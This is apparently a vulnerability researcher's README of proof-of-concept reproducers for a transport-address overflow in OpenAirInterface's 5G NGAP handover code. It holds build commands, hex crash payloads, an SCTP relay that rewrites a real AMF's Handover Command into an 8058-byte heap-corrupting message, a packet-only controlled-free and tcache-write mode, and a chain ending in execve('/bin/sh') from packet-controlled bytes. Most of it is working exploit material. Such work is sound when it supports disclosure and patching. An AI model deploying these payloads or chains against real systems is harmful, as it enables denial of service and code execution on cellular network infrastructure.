# OAI NGAP transport-address overflow reproducer

The first probe decodes two canonical payloadsIt demonstrates the missing bounds checks, but its
stack layout is not the production allocation layout.

Build against the analyzed OpenAirInterface tree:

```sh
gcc -O1 -g -fsanitize=address,undefined -fno-omit-frame-pointer \
  -I/data/git/openairinterface5g \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES \
  poc/oai_tnl_overflow_probe.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES/libasn1_ngap.a \
  -Wl,--no-whole-archive \
  -o /tmp/oai_tnl_overflow_probe
```

Handover Command Transfer UPER payload, corpus record
`dbe5a0275d20aef3`; it decodes a 26-byte address into a 20-byte destination:

```sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 \
  /tmp/oai_tnl_overflow_probe handover \
  50c065e36f6e646172792030207374646572723a204572726f72206465636f1bc02100002064696e
```

GTPTunnel APER payload, corpus record `a35d2ded35757ab2`; it decodes a
42-byte address into a 20-byte destination:

```sh
ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 \
  /tmp/oai_tnl_overflow_probe gtptunnel \
  20814e49010101fab6ea15195cdd0e40c6dfc6c69bc6c6c6c6c6c6c6c6c6c6c6000000c6c6c6c60000000a0000a7a7a700
```

Both commands produce an AddressSanitizer `stack-buffer-overflow` in the
isolated probe. In the analyzed production build, the setup-transfer copy is
compiled as `__memcpy_chk` and aborts for the 42-byte value. The handover
destination is heap-backed; the 26-byte corpus seed remains inside the larger
ITTI allocation.

To demonstrate the production-style handover allocation-boundary overwrite,
build the second probe:

```sh
gcc -O1 -g -fsanitize=address,undefined -fno-omit-frame-pointer \
  -I/data/git/openairinterface5g \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build \
  -I/data/git/openairinterface5g/openair2/COMMON \
  -I/data/git/openairinterface5g/common/utils \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/LTE/MESSAGES \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES \
  poc/oai_handover_heap_reach.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES/libasn1_ngap.a \
  -Wl,--no-whole-archive \
  -o /tmp/oai_handover_heap_reach

ASAN_OPTIONS=detect_leaks=0:halt_on_error=1 \
  /tmp/oai_handover_heap_reach 4096
```

The generated decoder accepts the 4096-byte extensible address and produces
a roughly 4 KiB nested transfer, below OAI's 65536-byte SCTP receive limit.
The probe places the copy in the final element of the 256-entry PDU-session
array and AddressSanitizer reports a `heap-buffer-overflow`.

For a network-level PoC, the first corpus payload belongs in the
`handoverCommandTransfer` OCTET STRING of a valid NGAP Handover Command. The
second belongs in the `UL-NGU-UP-TNLInformation` IE of a valid
`PDUSessionResourceSetupRequestTransfer`, itself carried by an Initial Context
Setup Request, PDU Session Resource Setup Request, or Handover Request. To
cross the handover ITTI allocation rather than only an inner array boundary,
use an overlong transfer in the final PDU-session-list item.

## End-to-end SCTP reproducer

`oai_ngap_sctp_peer.c` can act either as a minimal AMF-side SCTP server or as
an SCTP relay in front of a real AMF. Relay mode preserves the genuine UE,
PDU-session, target-gNB, and RRC handover transaction, changing only the
Handover Command's PDU-session list.

Build:

```sh
gcc -O2 -g -D_FORTIFY_SOURCE=3 -fstack-protector-strong \
  -Wall -Wextra -Werror \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES \
  poc/oai_ngap_sctp_peer.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES/libasn1_ngap.a \
  -Wl,--no-whole-archive -lsctp \
  -o /tmp/oai_ngap_sctp_peer
```

The included Compose overlay places the relay at `192.168.71.149`, forwards
to the real AMF at `192.168.71.132`, and replaces a genuine Handover Command
with 256 PDU-session items whose final transfer contains a 4096-byte address:

```sh
docker compose \
  -f /data/git/openairinterface5g/ci-scripts/yaml_files/5g_rfsimulator_n2_ho/docker-compose.yaml \
  -f poc/docker-compose.sctp-relay.override.yaml up -d
```

In a clean run, the UE first registered on source PCI 0 and established PDU
session 1 and DRB 1. Target PCI 1 generated a valid Handover Request
Acknowledge. The relay changed the AMF's 393-byte Handover Command into an
8058-byte command and delivered it over SCTP. The unchanged source CU-CP
aborted with exit code 134:

```text
free(): invalid next size (normal)
Main child exited with signal 'Aborted'
```

This is a reproducible packet-only heap-corruption denial of service in the
real stateful N2 handover path. It does not by itself demonstrate remote code
execution.

### Packet-only allocator-control probe

The direct AMF-side mode now also reproduces stronger primitives against the
unchanged CU-CP. One valid 20-byte command primes glibc's dynamic mmap
threshold. A second command uses 64 intentionally partial
`HandoverCommandTransfer` decodes followed by a 3904-byte address. In the
measured OAI image, the live final transfer is 0x6e4 bytes after the copy
destination. A uniform `0x41` payload therefore makes ASN.1 cleanup
dereference `0x4141414141414141`.

With the known 64-MiB-aligned NGAP arena base, `--handover-layout-free`
constructs valid fake ASN.1 objects and heap headers. GDB confirmed all of the
following from packets sent over SCTP:

```text
__libc_free(arena_base + 0x327d0)
tcache->entries[0] = arena_base + 0x33000
malloc(2) returned arena_base + 0x33000
attacker byte 0x5a was written at arena_base + 0x33000
```

This is a packet-only controlled free and safe-linked tcache allocation/write
primitive. The mode prompts for the assumed-known arena base after sending
the priming packet:

```sh
/tmp/oai_ngap_sctp_peer 192.168.71.149 \
  --handover-layout-free 5 1 5a
```

The offsets are specific to
`develop-31eb466a7d598a7f0a8850b0a7405dca16290b9a` and the documented direct
peer sequence. The eight-byte variant is an experimental same-entry reuse
intended to redirect `create_byte_array()` for `handoverCommand`; its
allocator cleanup and tcache-bin occupancy are not yet stable.

## Exploit-chain probes

The queued-message overlap probe uses a 92-byte network-derived transport
address to forge a tcache entry inside the live ITTI message. Two subsequent
64-byte network-copy allocations overwrite the queued
`handoverCommand.len` and `.buf`:

```sh
gcc -O2 -g -D_FORTIFY_SOURCE=3 -fstack-protector-strong \
  -Wall -Wextra -Werror \
  -I/data/git/openairinterface5g \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build \
  -I/data/git/openairinterface5g/openair2/COMMON \
  -I/data/git/openairinterface5g/common/utils \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/LTE/MESSAGES \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES \
  poc/oai_handover_queued_message_overlap.c \
  /data/git/openairinterface5g/common/utils/ds/byte_array.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair3/NGAP/MESSAGES/libasn1_ngap.a \
  -Wl,--no-whole-archive \
  -o /tmp/oai_handover_queued_message_overlap

/tmp/oai_handover_queued_message_overlap
```

The RRC callback probe arbitrarily frees an 80-byte handover-source object,
reclaims it with the real NR RRC UPER decoder, and verifies that a callback
written by the encoded HandoverCommand survives ASN.1 cleanup:

```sh
gcc -O2 -g -D_FORTIFY_SOURCE=3 -fstack-protector-strong \
  -Wall -Wextra -Werror \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES \
  poc/oai_rrc_callback_reclaim.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES/libasn1_nr_rrc.a \
  -Wl,--no-whole-archive \
  -o /tmp/oai_rrc_callback_reclaim

/tmp/oai_rrc_callback_reclaim
```

The final probe assumes code and heap addresses are known. It installs
`ho_cancel=free`, frees and reclaims the 720-byte RRC instance, installs
`ho_cancel=setcontext` through an inner 80-byte OCTET STRING, and executes
`execve("/bin/sh", ...)` from packet-controlled context bytes:

```sh
gcc -O2 -g -D_FORTIFY_SOURCE=3 -fstack-protector-strong \
  -Wall -Wextra -Werror \
  -I/data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES \
  poc/oai_rrc_setcontext_chain.c \
  -Wl,--whole-archive \
  /data/git/openairinterface5g/cmake_targets/ran_build/build/openair2/RRC/NR/MESSAGES/libasn1_nr_rrc.a \
  -Wl,--no-whole-archive \
  -o /tmp/oai_rrc_setcontext_chain

/tmp/oai_rrc_setcontext_chain
od -An -c /tmp/oai_setcontext_rce_proof
```

Expected proof-file content:

```text
packet-controlled
```
